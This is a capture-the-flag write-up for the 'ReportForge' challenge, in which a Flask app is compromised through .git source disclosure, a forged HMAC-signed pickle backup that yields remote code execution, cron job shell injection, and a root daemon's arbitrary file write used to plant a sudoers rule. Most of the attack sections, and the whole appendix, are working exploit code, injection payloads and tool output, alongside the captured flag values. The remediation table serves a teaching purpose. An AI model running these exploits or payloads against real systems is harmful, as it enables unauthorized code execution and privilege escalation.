# ReportForge — Full Challenge Writeup

> CTF category: **MISC == Web → Linux privilege escalation (multi-stage chain)**
> Result: **root** — both flags captured.
> Author: hackerayu

---

## 0. TL;DR / Flag summary

| Flag | Location | Value |
|------|----------|-------|
| user | `/home/analyst/user.txt` | `bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}` |
| root | `/root/root.txt` | `bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}` |

Full kill chain:

```
.git source disclosure
      │  (recover app.py)
      ▼
hardcoded HMAC key  +  pickle.loads() on import
      │  (forge a signed malicious .rfbak)
      ▼
RCE as www-data
      │  (root cron runs process-queue.sh as analyst; unquoted $name -> sh -c injection)
      ▼
RCE as analyst  ──► user.txt
      │  (custom root daemon /usr/local/sbin/reportd on /run/reportd.sock, group analyst)
      ▼
arbitrary root file write  →  /etc/sudoers.d/pwn  →  sudo cat /root/root.txt
      ▼
root.txt
```

---

## 1. Orientation — what the app is

ReportForge is a small "internal report management portal." On first contact the
landing page is a login form (`/login`) with a register link (`/register`). After
registering and logging in, the authenticated area exposes:

| Route | Purpose |
|-------|---------|
| `/` | Dashboard (your reports + reports shared with you, tag filter) |
| `/report/new` | Create a report (title, body, tags) |
| `/report/<id>` | View a report; owner sees export + share controls |
| `/report/<id>/share` | Share a report with another username |
| `/report/<id>/export` | Download a signed `.rfbak` backup |
| `/report/import` | Upload a `.rfbak` backup to restore a report |
| `/profile` | Change password |

Server banner: `Werkzeug/2.2.2 Python/3.11.2`. This immediately says "small Flask
app" — which frames the whole challenge: find the web bug, get code execution,
then escalate on the box.

Registration is open, so we create an account and log in:

```
testuser / testpass123   →   uid 1
```

The session cookie is a normal Flask `itsdangerous` cookie:

```
session=eyJ1aWQiOjF9.axTzdQ.usqS6-qP6dTSL95IyYXwOtd11nc
        └── base64('{"uid":1}') ┘
```

The payload decodes to `{"uid": 1}`. The signature part is HMAC-SHA1. We do not
need to forge it: we legitimately own uid 1.

---

## 2. Vulnerability #1 — `.git` source disclosure

While enumerating common paths, one stood out:

```
200  .git/HEAD
404  .env
404  app.py
404  robots.txt
404  static/
```

`/.git/HEAD` returned `200` with a body of `ref: refs/heads/master`. The response
carried `Content-Disposition: inline; filename=HEAD` — that is Flask `send_file`,
not a static-file default. So the application deliberately exposes its `.git`
directory through a route.

Fetching refs/logs confirmed a real repository:

```
GET /.git/refs/heads/master   →  923ef92a77228884b1d0c629736dbe29e811a10a
GET /.git/logs/HEAD           →  ... commit (initial): ReportForge app
```

Because the objects are loose (no packfile), we can reconstruct the source by
walking git objects manually (zlib-decompressing each `<sha[0:2]>/<sha[2:]>`):

```
commit 923ef92a...  → tree c517b80f...
tree                → app.py (blob 5f671220...) + templates/
```

That yields the complete `app.py` (9,818 bytes). The vulnerable route is literally
in the source:

```python
@app.route("/.git/<path:filename>")
def git_files(filename):
    if ".." in filename:
        abort(404)
    gitdir = os.path.realpath(os.path.join(REPO_DIR, ".git"))
    rp = os.path.realpath(os.path.join(gitdir, filename))
    if rp.startswith(gitdir + os.sep) and os.path.isfile(rp):
        return send_file(rp)
    abort(404)
```

**Why it matters:** source disclosure converts a black-box web target into a
white-box one. It hands us the DB schema, the secrets, and — crucially — the
backup format and a deserialization sink.

---

## 3. Reading the source — the interesting parts

### 3.1 Configuration

```python
DB_PATH   = os.environ.get("RF_DB", "/var/lib/reportforge/reportforge.db")
REPO_DIR  = os.environ.get("RF_REPO", os.path.dirname(os.path.abspath(__file__)))

SECRET_KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

app = Flask(__name__)
app.secret_key = os.urandom(32)
```

Two separate secrets:

* `app.secret_key = os.urandom(32)` → random every boot, so the Flask session
  cookie is **not** forgeable (good hygiene, irrelevant to us).
* `SECRET_KEY` (a module-level constant) → **hardcoded** and used only to sign
  report backups. This is the one that matters.

`REPO_DIR` resolves to `/opt/reportforge`, so the repo (and `.git`) live there.

### 3.2 Backup export — how a `.rfbak` is built

```python
def _sign(raw):
    return hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()

@app.route("/report/<int:rid>/export")
def export_report(rid):
    ...
    payload = {"title": report["title"], "body": report["body"], "tags": report["tags"]}
    raw = pickle.dumps(payload)
    blob = base64.b64encode(raw).decode()
    content = f"{_sign(raw)}.{blob}"
    return Response(content, mimetype="application/octet-stream", ...)
```

So a backup file is:

```
<hex HMAC-SHA256(SECRET_KEY, pickle_bytes)> "." <base64(pickle_bytes)>
```

We verified this offline against a real export: the first 64 ASCII characters are
the hex digest, then `.`, then the base64 pickle.

### 3.3 Backup import — the deserialization sink

```python
@app.route("/report/import", methods=["GET", "POST"])
def import_report():
    user = current_user()
    if not user:
        return redirect(url_for("login"))
    if request.method == "POST":
        f = request.files.get("backup")
        ...
        content = f.read().decode()
        sig, blob = content.strip().split(".", 1)
        raw = base64.b64decode(blob)
        if not hmac.compare_digest(sig, _sign(raw)):
            flash("Invalid backup signature.")
            return render_template("import_report.html", user=user)
        data = pickle.loads(raw)          # <-- RCE
        db = get_db()
        db.execute("INSERT INTO reports (owner_id, title, body, tags) VALUES (?,?,?,?)",
                   (user["id"], str(data.get("title", "")), str(data.get("body", "")),
                    str(data.get("tags", ""))))
        db.commit()
        flash("Report imported.")
        return redirect(url_for("dashboard"))
```

The design intends: "only backups produced by ReportForge (valid signature) are
accepted." But the signature key is a **hardcoded constant that we just read via
`.git`**, and the data format is **pickle**. HMAC only proves *we know the key* —
it says nothing about whether the bytes are safe to unpickle. Knowing the key lets
us mint an arbitrary pickle that passes the check, and `pickle.loads` then runs
whatever we put in it.

---

## 4. Vulnerability #2 — forgeable signature → pickle RCE

### 4.1 The payload

`pickle` executes code during loading via `__reduce__`. We define a class whose
`__reduce__` returns a callable + arguments; on `pickle.loads` the interpreter
calls it. The cleanest primitive is `eval`:

```python
class P:
    def __reduce__(self):
        return (eval, (EXPR,))
```

If `EXPR` is a Python expression that (a) runs our shell command and (b) returns a
dict, then after `data = pickle.loads(raw)` the view still works normally. We use:

```
(__import__('builtins').exec("<our code>"), {'title':'p','body':'p','tags':'p'})[1]
```

`exec(...)` runs arbitrary Python inside the Flask process; the tuple index `[1]`
returns the dict so the rest of the import handler doesn't error.

To **get the output back** we must be clever: `subprocess.run` result isn't
returned to the HTTP response. Two options were considered:

* write the output into `/opt/reportforge/.git/...` and fetch it back over the
  `.git` route — this failed because `/opt/reportforge/.git` is **root-owned** and
  the Flask process is `www-data`, which cannot write there;
* write the output into the application's own SQLite database as a new report and
  read it back through the normal UI — this works because the DB
  (`/var/lib/reportforge/reportforge.db`) is owned by `www-data`.

So the injected Python does:

```python
import sys, os, sqlite3, subprocess
m  = sys.modules.get('__main__')
db = getattr(m, 'DB_PATH', '/var/lib/reportforge/reportforge.db')
out = subprocess.run(CMD, shell=True, capture_output=True, text=True)
body = out.stdout + out.stderr
c = sqlite3.connect(db)
c.execute("INSERT INTO reports(owner_id,title,body,tags) VALUES(?,?,?,'x')",
          (1, 'EXFIL', body))
c.commit(); c.close()
```

Then we fetch the latest report and read the command output out of its body.

### 4.2 Signing the malicious backup

We sign the malicious pickle with the leaked key, exactly the way the server does:

```python
raw  = pickle.dumps(P())
sig  = hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()
blob = base64.b64encode(raw).decode()
open('x.rfbak','w').write(sig + "." + blob)
```

Upload it to `/report/import` → the HMAC check passes → `pickle.loads` → code runs.

### 4.3 Confirmed foothold

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
3e044dfd8e88
```

We are `www-data` inside the container. Note the server's default error message on
failure is `"Import failed: invalid backup file."`; a *signature* failure instead
prints `"Invalid backup signature."`. Seeing the former (generic) message while
the order/code ran is the tell that the signature passed and the payload executed.

A reusable helper (`/tmp/rf.py`) was built so every later command is just
`run("<shell command>")`: it builds the signed pickle, uploads it, and returns the
captured output from the newly-created report.

---

## 5. Vulnerability #3 — cron job command injection → `analyst`

### 5.1 The pivot

Enumerating as `www-data` turned up a root-owned cron entry:

```
/etc/cron.d/reportforge:
* * * * * analyst /opt/reportforge/bin/process-queue.sh
```

So every minute, **`cron` (root) launches `process-queue.sh` as the `analyst`
user**. The script:

```sh
#!/bin/sh
SPOOL=/var/spool/reportforge
RENDERED=/var/lib/reportforge/rendered
EXPORTS=/home/analyst/exports
mkdir -p "$EXPORTS"
for job in "$SPOOL"/*.job; do
    [ -e "$job" ] || continue
    rid=$(grep '^report_id:' "$job" | cut -d: -f2- | tr -d ' ')
    name=$(grep '^output_name:' "$job" | cut -d: -f2- | sed 's/^[[:space:]]*//')
    sh -c "cp $RENDERED/$rid.html $EXPORTS/$name.rfbak 2>/dev/null"
    rm -f "$job"
done
```

The spool directory is:

```
drwxrwx--- 1 analyst www-data  /var/spool/reportforge
```

Group `www-data` → **we can create `.job` files**. The script then interpolates
our `report_id` and `output_name` values **unquoted** into a `sh -c "..."` string.
That is classic command injection: `;`, `|`, `$()`, backticks, etc. in either field
become shell syntax.

### 5.2 The injection

We drop a job whose `output_name` is:

```
x; sh /var/lib/reportforge/rendered/p.sh; #
```

which turns the executed command into:

```
cp /var/lib/reportforge/rendered/1.html /home/analyst/exports/x; sh /var/lib/reportforge/rendered/p.sh; #.rfbak 2>/dev/null
```

The `#` comments out the trailing `.rfbak 2>/dev/null`. The shell now runs our
script as **analyst**.

A subtlety cost one iteration: `/var/lib/reportforge/rendered` is owned by
**`www-data`**, so `analyst` cannot create files there. Writing the script's output
to that directory silently failed. Redirecting output to `/tmp` (world-writable)
fixed it.

### 5.3 Confirmed `analyst` + user flag

```
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
...
== user.txt ==
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

`/home/analyst/user.txt` is mode `640 analyst:analyst`, so only analyst can read it
— hence the pivot was required.

---

## 6. Enumeration as `analyst`

With a reliable "run a command as analyst" primitive (cron injection every
minute), we enumerate:

```
== ps ==
root  2  /usr/local/sbin/reportd
root  4  cron
...
== socket ==
srw-rw---- 1 root analyst 0  /run/reportd.sock
== listening ==
u_str LISTEN  /run/reportd.sock
```

* `sudo -n -l` → password required (no NOPASSWD, no trivial sudo).
* SUID set is the stock Debian set (`mount`, `umount`, `su`, `sudo`, `passwd`, ...)
  — nothing custom.
* `getcap -r /` → none.
* The interesting artifact is a **custom root daemon**, `/usr/local/sbin/reportd`,
  listening on a Unix socket that is **group `analyst` and mode 0660** — i.e.
  `analyst` is explicitly allowed to talk to it.

That is the intended privilege boundary: `reportd` is the root component, and the
`analyst` group is the trust group.

---

## 7. Vulnerability #4 — `reportd`: root arbitrary file write

### 7.1 Getting the binary

`/usr/local/sbin/reportd` is mode `755`, so `www-data` can read it. We base64 it
out through the RCE exfil channel, decode it locally, and confirm:

```
ELF 64-bit LSB pie executable, x86-64, not stripped
symbols: main, do_write
```

`not stripped` makes this trivial — `objdump -d --disassemble=main` and
`--disassemble=do_write` give clean assembly.

### 7.2 What `main` does (reversed)

1. `socket(AF_UNIX=1, SOCK_STREAM=1, 0)`.
2. `unlink("/run/reportd.sock")`, then `bind()` to it.
3. `listen(fd, 5)`.
4. `chown("/run/reportd.sock", 0, 1002)` → owner root, group **1002 (analyst)**.
5. `chmod("/run/reportd.sock", 0x1b0)` → `0660` (`srw-rw----`).
6. Loop: `accept()`, `read(fd, buf, 0xfff)`, NUL-terminate.
7. Tokenise with `strtok`:
   * `f1 = strtok(buf, "|")`
   * `f2 = strtok(NULL, "|")`
   * `f3 = strtok(NULL, "|")`
   * `f4 = strtok(NULL, "")`  ← empty delimiter ⇒ glibc returns the *entire
     remainder* (everything after the third `|`, newlines included).
8. Authorization: `atoi(f1)` must equal `1001` (`0x3e9`). Otherwise it replies
   `DENIED: not authorized` and closes.
9. It requires `f2 == "WRITE"`, and `f3`, `f4` non-NULL. Otherwise
   `ERROR: bad request`.
10. Otherwise `do_write(connfd, f3, f4)`.

### 7.3 What `do_write` does

```
fopen(f3, "w")          ; open the attacker path for writing
if (!fp)  dprintf(fd, "ERROR: cannot open %s\n", f3)
fputs(f4, fp)           ; write attacker content
fclose(fp)
dprintf(fd, "OK: wrote %zu bytes to %s\n", strlen(f4), f3)
```

There is **no path restriction, no ownership check, no validation** — and the
process runs as **root**. It is a textbook "write any file as root" primitive.

Caveat: it uses `fputs`, so content is a C string — it stops at the first NUL
byte. We can't drop a binary this way, but we don't need to: text files
(`/etc/sudoers.d/*`, `/etc/cron.d/*`, `/root/.ssh/authorized_keys`, etc.) are
perfect.

Wire format:

```
1001|WRITE|<path>|<content>
```

### 7.4 Exploiting it

`analyst` connects to `/run/reportd.sock` and sends:

```
1001|WRITE|/etc/sudoers.d/pwn|analyst ALL=(ALL) NOPASSWD: ALL\n
```

The daemon (root) writes `/etc/sudoers.d/pwn` containing a NOPASSWD rule for
`analyst`. Because the file is created by root and is not group/other-writable,
`sudo` accepts it.

As a belt-and-braces backup we also wrote a root cron drop-in:

```
1001|WRITE|/etc/cron.d/pwn|* * * * * root cat /root/root.txt > /tmp/root_cron.txt 2>&1; chmod 644 /tmp/root_cron.txt\n
```

Then, immediately, as `analyst`:

```
sudo -n cat /root/root.txt
```

### 7.5 Confirmed root

Daemon replies and the sudo read both succeeded:

```
r1=b'OK: wrote 32 bytes to /etc/sudoers.d/pwn\n'
r2=b'OK: wrote 90 bytes to /etc/cron.d/pwn\n'
sudo_rc=0
sudo_out=bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
sudo_err=
```

(32 bytes is exactly `analyst ALL=(ALL) NOPASSWD: ALL\n`, confirming the write.)

**Root flag:** `bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}`

---

## 8. Why each step was necessary (the "why", not just the "how")

* **`.git` exposure** wasn't the flag itself — it was the *enabler*. Without source
  we'd be guessing the backup crypto and the pickle sink. Source disclosure is
  consistently one of the highest-value web findings because it collapses the
  search space.
* **Hardcoded key alone** is bad but not fatal; **pickle alone** is bad but needs a
  way in. The two together are fatal: the HMAC gives a false sense of safety while
  the constant key makes it forgeable, and the deserializer turns "restore a
  backup" into RCE.
* **The cron pivot** is a privilege *boundary crossing*: `www-data` (web) cannot
  read `analyst`'s files, but a root-scheduled job runs as `analyst` and consumes
  attacker-writable, attacker-controlled input through `sh -c`.
* **`reportd`** is the final boundary: `analyst` is deliberately trusted by a root
  daemon that writes arbitrary files. That is the intended "get root" primitive.

Each stage only gives the next identity; none alone reaches the flag. That is the
shape of a good multi-stage CTF.

---

## 9. Remediation (defensive takeaways)

| # | Issue | Fix |
|---|-------|-----|
| 1 | `.git` served over HTTP | Never deploy VCS metadata; remove the `.git` route; ship only runtime files. |
| 2 | Hardcoded HMAC key | Load secrets from env/secret manager; rotate; never commit. |
| 3 | `pickle.loads` on user data | Use a safe format (JSON). A MAC authenticates *origin*, not *safety*. Never unpickle untrusted bytes. |
| 4 | Cron job shell injection | Don't build `sh -c` strings from input. Validate `report_id` as int, allowlist `output_name` (`^[A-Za-z0-9_-]+$`), and invoke `cp -- "$RENDERED/$rid.html" "$EXPORTS/$name.rfbak"` without an intermediate shell. |
| 5 | Root file-writer daemon | Don't run a generic writer as root. If unavoidable: check `SO_PEERCRED` for an exact uid, restrict to an allowlisted directory, reject `..`, and create files `O_EXCL` with fixed modes. |
| 6 | Least privilege | The web app should not have write access to a spool consumed by a more-privileged user; separate the trust domains. |

---

## 10. Appendix — exploit scripts

### A. Signed-pickle RCE helper (`rf.py`)

```python
import hmac, hashlib, base64, pickle, requests, re
BASE='http://TARGET:PORT'
SESS='<your flask session cookie>'
SECRET_KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def run(cmd, title='EXFIL', uid=1):
    code = (
        "import sys,os,sqlite3,subprocess\n"
        "m=sys.modules.get('__main__')\n"
        "db=getattr(m,'DB_PATH','/var/lib/reportforge/reportforge.db')\n"
        "out=subprocess.run(%r,shell=True,capture_output=True,text=True)\n"
        "body=out.stdout+out.stderr\n"
        "c=sqlite3.connect(db); c.execute("
        "\"INSERT INTO reports(owner_id,title,body,tags) VALUES(?,?,?,'x')\","
        "(%d,%r,body)); c.commit(); c.close()\n" % (cmd, uid, title)
    )
    expr = "(__import__('builtins').exec(" + repr(code) + "),{'title':'p','body':'p','tags':'p'})[1]"
    class P:
        def __reduce__(self): return (eval, (expr,))
    raw = pickle.dumps(P())
    sig = hmac.new(SECRET_KEY, raw, hashlib.sha256).hexdigest()
    open('/tmp/_x.rfbak','w').write(sig + "." + base64.b64encode(raw).decode())
    s = requests.Session(); s.cookies.set('session', SESS)
    with open('/tmp/_x.rfbak','rb') as f:
        s.post(BASE + '/report/import', files={'backup': f}, timeout=30)
    d = s.get(BASE + '/', timeout=30).text
    for rid in sorted({int(x) for x in re.findall(r'/report/(\d+)', d)}, reverse=True):
        v = s.get(f'{BASE}/report/{rid}', timeout=30).text
        if title in v:
            return v.split('white-space:pre-wrap;">',1)[1].split('</div>',1)[0]
    return None
```

### B. `reportd` client (`sock.py`, run as `analyst`)

```python
import socket, subprocess, os

def send(payload):
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(5)
    s.connect('/run/reportd.sock')
    s.sendall(payload)
    r = s.recv(4096)
    s.close()
    return r

# root arbitrary file write
r1 = send(b"1001|WRITE|/etc/sudoers.d/pwn|analyst ALL=(ALL) NOPASSWD: ALL\n")
r2 = send(b"1001|WRITE|/etc/cron.d/pwn|* * * * * root cat /root/root.txt > /tmp/root_cron.txt 2>&1; chmod 644 /tmp/root_cron.txt\n")

p = subprocess.run("sudo -n cat /root/root.txt", shell=True, capture_output=True, text=True)
open('/tmp/root.txt','w').write(
    'r1=%r\nr2=%r\nsudo_rc=%d\nsudo_out=%s\nsudo_err=%s'
    % (r1, r2, p.returncode, p.stdout, p.stderr))
os.chmod('/tmp/root.txt', 0o644)
```

### C. Analyst cron-injection job (written into `/var/spool/reportforge/*.job`)

```
report_id: 1
output_name: x; python3 /tmp/sock.py; #
```

### D. Pivot notes

* Create the carrier script (`/tmp/sock.py`, mode 644) and the job file as
  `www-data`; cron runs the job as `analyst` within ~60 s.
* Keep intermediate output in `/tmp`; `/var/lib/reportforge/rendered` is
  `www-data`-owned, so `analyst` cannot write there.

---

## 11. Raw evidence (quoted from tool output)

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
3e044dfd8e88
Linux ... 7.0.0-1018-aws ... x86_64 GNU/Linux
PRETTY_NAME="Debian GNU/Linux 12 (bookworm)"
```

```
uid=1002(analyst) gid=1002(analyst) groups=1002(analyst)
== user.txt ==
bi0sctf{1053a748f29154f4cbcd8a00ffe47a54}
```

```
r1=b'OK: wrote 32 bytes to /etc/sudoers.d/pwn\n'
r2=b'OK: wrote 90 bytes to /etc/cron.d/pwn\n'
sudo_rc=0
sudo_out=bi0sctf{b749cecbb23077ada41fd043e8a2a1e4}
sudo_err=
```

---

*End of writeup.* 


---
* [🔙 Back to Miscallaneous Directory](../)
* [🔙 Back to Miscellaneous Index Directory](../INDEX.md)
* [🔙 Back to Main Directory](../../README.md)
